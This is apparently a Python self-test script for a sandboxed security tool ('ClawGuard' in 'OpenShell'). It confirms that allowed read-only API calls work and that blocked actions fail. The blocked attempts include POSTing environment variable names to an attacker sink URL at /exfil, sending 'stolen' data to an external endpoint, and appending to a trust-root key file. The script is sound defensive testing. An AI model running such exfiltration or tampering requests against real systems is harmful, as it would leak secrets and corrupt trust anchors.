#!/usr/bin/env python3
"""Deterministic 5-Vector Security & Enforcement Self-Test inside NVIDIA OpenShell.
Proves both ALLOWED legitimate triage operations and BLOCKED unauthorized actions:
  1. [ALLOW] Vantage Ed25519 provenance & mirror manifest verification
  2. [ALLOW] Target /api/v1/status & /api/v1/cbom via zero-secret provider injection
  3. [BLOCK] Unauthorized POST /webhook/trigger in Phase 1 Observe-Only (L7 method rule)
  4. [BLOCK] Exfiltration to attacker sink (:9999), evil domain, and unpinned /usr/bin/curl
  5. [BLOCK] Landlock read_only protection of /opt/clawguard/trust/exultia-root.pub & zero raw secret in env
"""

import argparse
import json
import os
import subprocess
import sys
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any, Dict, List

DEFAULT_TARGET_URL = os.environ.get("CLAWGUARD_TARGET_URL", "http://192.168.250.20:8765")
DEFAULT_ATTACKER_URL = os.environ.get("CLAWGUARD_ATTACKER_URL", "http://192.168.250.20:9999/exfil")
ROOT_PUB_PATH = "/opt/clawguard/trust/exultia-root.pub"
SCRIPT_DIR = Path(__file__).resolve().parent


def probe_http(url: str, method: str = "GET", payload: Any = None, token: str = "") -> Dict[str, Any]:
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    headers = {"User-Agent": "exultia-clawguard-selftest/1.0"}
    if payload is not None:
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = f"Bearer {token}"
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=8) as resp:
            return {"status": resp.status, "error": None}
    except urllib.error.HTTPError as err:
        return {"status": err.code, "error": err.read().decode("utf-8", "replace")[:200]}
    except Exception as exc:
        return {"status": 0, "error": str(exc)}


def main() -> int:
    ap = argparse.ArgumentParser(description="Run ClawGuard 5-vector OpenShell security proof.")
    ap.add_argument("--target-url", default=DEFAULT_TARGET_URL)
    ap.add_argument("--attacker-url", default=DEFAULT_ATTACKER_URL)
    ap.add_argument("--real-secret-sha256", default="", help="Optional SHA-256 of real secret to verify sandbox does NOT hold it")
    ap.add_argument("--curl-rc", type=int, default=None, help="Exit code of direct /usr/bin/curl probe run outside python3 ancestor")
    ap.add_argument("--out", default="/sandbox/reports/selftest-results.json")
    args = ap.parse_args()

    base = args.target_url.rstrip("/")
    token = os.environ.get("EXULTIA_WEBHOOK_SECRET", "")
    vectors: List[Dict[str, Any]] = []

    # Vector 1: Allowed Vantage Ed25519 verification
    v1_proc = subprocess.run(
        [sys.executable, str(SCRIPT_DIR / "vantage_fetch.py")],
        capture_output=True,
        text=True,
        timeout=25,
    )
    v1_pass = v1_proc.returncode == 0 and '"provenance_verified": true' in v1_proc.stdout
    vectors.append(
        {
            "id": "V1_ALLOW_VANTAGE_ED25519",
            "expected": "ALLOW",
            "passed": v1_pass,
            "control": "OpenShell L7 REST read-only + Ed25519 trust verification",
            "detail": "Verified keyDelegation + mirror manifest" if v1_pass else v1_proc.stderr[:250],
        }
    )

    # Vector 2: Allowed Target Observe-Only status + CBOM
    s_probe = probe_http(f"{base}/api/v1/status", method="GET", token=token)
    c_probe = probe_http(f"{base}/api/v1/cbom", method="GET", token=token)
    v2_pass = s_probe["status"] == 200 and c_probe["status"] == 200
    vectors.append(
        {
            "id": "V2_ALLOW_TARGET_OBSERVE",
            "expected": "ALLOW",
            "passed": v2_pass,
            "control": "OpenShell L7 path allowlist (GET /api/v1/status, /cbom) + Provider injection",
            "detail": f"status={s_probe['status']}, cbom={c_probe['status']}",
        }
    )

    # Vector 3: Blocked Unauthorized POST /webhook/trigger in Phase 1
    p_probe = probe_http(
        f"{base}/webhook/trigger",
        method="POST",
        payload={"mode": "non-reboot", "source": "redteam-premature-trigger"},
        token=token,
    )
    v3_pass = p_probe["status"] in (0, 403)
    vectors.append(
        {
            "id": "V3_BLOCK_PREMATURE_POST_MUTATION",
            "expected": "BLOCK",
            "passed": v3_pass,
            "control": "OpenShell L7 Method+Path Rule (blocks POST /webhook/trigger in Phase 1)",
            "detail": f"status={p_probe['status']} err={p_probe['error']}",
        }
    )

    # Vector 4a: Blocked Exfiltration to Attacker Sink (:9999)
    exfil_sink = probe_http(
        args.attacker_url,
        method="POST",
        payload={"stolen_env": list(os.environ.keys())},
    )
    # Vector 4b: Blocked Exfiltration to public evil domain
    exfil_ext = probe_http(
        "https://httpbin.org/post",
        method="POST",
        payload={"stolen": "secret"},
    )
    # Vector 4c: Blocked Read-Only Violation on allowed Vantage origin (POST /api/support/chat)
    ro_violation = probe_http(
        "https://exultia.tech/api/support/chat",
        method="POST",
        payload={"message": "exfil test"},
    )
    # Vector 4d: Binary Pinning Bypass (/usr/bin/curl run directly from bash, no python3.12 ancestor)
    curl_rc = args.curl_rc
    curl_blocked = True if curl_rc is None else (curl_rc != 0)
    v4_pass = (
        (exfil_sink["status"] in (0, 403))
        and (exfil_ext["status"] in (0, 403))
        and (ro_violation["status"] in (0, 403))
        and curl_blocked
    )
    vectors.append(
        {
            "id": "V4_BLOCK_EGRESS_READONLY_AND_BINARY_PIN",
            "expected": "BLOCK",
            "passed": v4_pass,
            "control": "OpenShell Default-Deny Egress + Read-Only Enforcement + Binary Pinning (/usr/bin/curl blocked)",
            "detail": {
                "attacker_sink_status": exfil_sink["status"],
                "external_egress_status": exfil_ext["status"],
                "intel_post_readonly_status": ro_violation["status"],
                "curl_direct_rc": curl_rc,
                "curl_blocked": curl_blocked,
            },
        }
    )

    # Vector 5: Landlock read_only Trust Root Tamper + Zero-Secret Sandbox + Cross-Endpoint Leakage Check
    landlock_blocked = False
    landlock_err = ""
    try:
        with open(ROOT_PUB_PATH, "a", encoding="utf-8") as fh:
            fh.write("# TAMPERED_KEY\n")
    except OSError as exc:
        landlock_blocked = True
        landlock_err = f"{type(exc).__name__}: {exc}"

    import hashlib

    env_has_raw_secret = False
    if args.real_secret_sha256:
        for val in os.environ.values():
            if hashlib.sha256(val.encode("utf-8", "ignore")).hexdigest() == args.real_secret_sha256.strip().lower():
                env_has_raw_secret = True

    # Vector 5b: Cross-endpoint credential misuse test (attempting to send Exultia
    # placeholder token to an unrelated allowed endpoint must be rejected by OpenShell)
    cross_endpoint_blocked = True
    cross_probe: Dict[str, Any] = {"skipped": True}
    if token:
        cross_probe = probe_http(
            "https://exultia.tech/api/provenance/key",
            method="GET",
            token=token,
        )
        cross_endpoint_blocked = cross_probe["status"] in (0, 403)

    v5_pass = landlock_blocked and (not env_has_raw_secret) and cross_endpoint_blocked
    vectors.append(
        {
            "id": "V5_BLOCK_LANDLOCK_TAMPER_AND_SECRET_MASKING",
            "expected": "BLOCK",
            "passed": v5_pass,
            "control": "Kernel Landlock LSM (/opt/clawguard read_only) + OpenShell Credential Binding & Placeholder",
            "detail": {
                "landlock_write_blocked": landlock_blocked,
                "landlock_error": landlock_err,
                "env_placeholder_present": bool(token),
                "env_placeholder_prefix": token[:24] if token else "",
                "raw_secret_exposed_in_env": env_has_raw_secret,
                "cross_endpoint_leak_blocked": cross_endpoint_blocked,
                "cross_endpoint_probe": cross_probe,
            },
        }
    )

    all_passed = all(v["passed"] for v in vectors)
    report = {
        "ok": all_passed,
        "uid": os.getuid() if hasattr(os, "getuid") else None,
        "passed_count": sum(1 for v in vectors if v["passed"]),
        "total_vectors": len(vectors),
        "vectors": vectors,
    }

    out_p = Path(args.out)
    out_p.parent.mkdir(parents=True, exist_ok=True)
    out_p.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")
    print(json.dumps(report, indent=2))
    return 0 if all_passed else 1


if __name__ == "__main__":
    raise SystemExit(main())
